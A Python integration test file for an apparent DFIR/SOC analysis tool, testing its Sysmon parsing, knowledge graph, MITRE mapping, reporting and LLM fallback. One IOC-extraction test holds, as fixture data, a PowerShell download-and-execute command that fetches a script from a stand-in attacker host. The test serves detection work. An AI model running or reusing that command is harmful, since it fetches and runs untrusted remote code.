"""Integration tests for contracts, KG, explainability, structured LLM fallback."""

from __future__ import annotations

import os
from pathlib import Path

os.environ.setdefault("ATHENA_OFFLINE_LLM", "1")
os.environ.setdefault("ATHENA_SKIP_MITRE", "1")

from athena.engines.soc.forensics import extract_iocs_from_events
from athena.engines.soc.sysmon_parser import SysmonParser
from athena.knowledge.graph import KnowledgeGraph
from athena.llm.ollama_client import OllamaClient
from athena.models.contracts import (
    AnalysisRequest,
    AnalysisResult,
    Intent,
    MitreMapping,
    RiskAssessment,
    RiskLevel,
)
from athena.orchestrator.orchestrator import Orchestrator
from athena.report.generator import ReportGenerator

ROOT = Path(__file__).resolve().parents[1]
ADVANCED = ROOT / "test_advanced.json"


def test_contracts_roundtrip():
    r = AnalysisResult(
        summary="demo", risk=RiskAssessment(score=10, level=RiskLevel.MEDIO)
    )
    d = r.to_legacy_dict()
    assert d["explainability"]["risk_level"] == "MEDIO"
    assert d["risk"]["level"] == "MEDIO"


def test_kg_sqlite_relations(tmp_path):
    db = tmp_path / "t.sqlite3"
    kg = KnowledgeGraph(db_path=db)
    kg.upsert_node("technique", "T1059.001", "PowerShell")
    kg.add_detection_rule("r1", "PS", ["T1059.001"])
    kg.add_ioc("ip", "1.2.3.4", links=[("ASSOCIATED_WITH", "technique", "T1059.001")])
    assert kg.stats()["node_count"] >= 3
    assert kg.stats()["edge_count"] >= 2
    insight = kg.insights_for_techniques(["T1059.001"])
    assert insight["detection_rules"] or insight["related_iocs"] or insight["paths"] is not None
    kg.close()


def test_ioc_extraction():
    events = [
        {
            "command_line": "powershell -c IEX (New-Object Net.WebClient).DownloadString('http://evil.example/a.ps1')",
            "image": "powershell.exe",
        }
    ]
    iocs = extract_iocs_from_events(events)
    types = {i["type"] for i in iocs}
    assert "url" in types or "domain" in types


def test_orchestrator_analyze_pipeline():
    orch = Orchestrator()
    for tid in ["T1059.001", "T1059.003", "T1105", "T1053.005", "T1047"]:
        orch.kg.upsert_node("technique", tid, tid)
        orch.kg.techniques[tid] = {
            "id": tid,
            "name": tid,
            "description": "",
            "tactics": [],
        }
    req = AnalysisRequest(
        intent=Intent.ANALYZE_LOGS,
        raw_input=str(ADVANCED),
        options={"enable_llm": False},
    )
    result = orch.run(req)
    assert result.status == "ok"
    assert result.events_parsed >= 5
    assert result.findings
    assert result.evidence
    assert result.mitre_mappings
    tech_findings = [f for f in result.findings if f.kind.value == "technique"]
    assert tech_findings
    assert all(f.evidence_refs for f in tech_findings)
    assert result.risk.level in {
        RiskLevel.BASSO,
        RiskLevel.MEDIO,
        RiskLevel.ALTO,
        RiskLevel.CRITICO,
    }
    assert result.forensic.timeline
    legacy = result.to_legacy_dict()
    assert "mitre_suggestions" in legacy
    assert legacy["explainability"]["risk_level"] == result.risk.level.value
    md = ReportGenerator().generate_markdown(result)
    assert "Athena DFIR" in md


def test_llm_structured_fallback_no_invented_mitre():
    client = OllamaClient()
    result = AnalysisResult(
        summary="det summary",
        mitre_mappings=[
            MitreMapping(technique_id="T1059.001", name="PowerShell", confidence=0.8)
        ],
        risk=RiskAssessment(score=40, level=RiskLevel.MEDIO),
    )
    narrative = client.explain_structured(result)
    assert narrative.summary
    scrubbed = client._scrub_mitre("Uses T1059.001 and T9999", {"T1059.001"})
    assert "T1059.001" in scrubbed
    assert "T9999" not in scrubbed or "redacted" in scrubbed


def test_parser_allows_project_fixture():
    p = SysmonParser()
    events = p.parse(str(ADVANCED))
    assert events and "error" not in events[0]
    assert events[1].get("parent_process_guid")
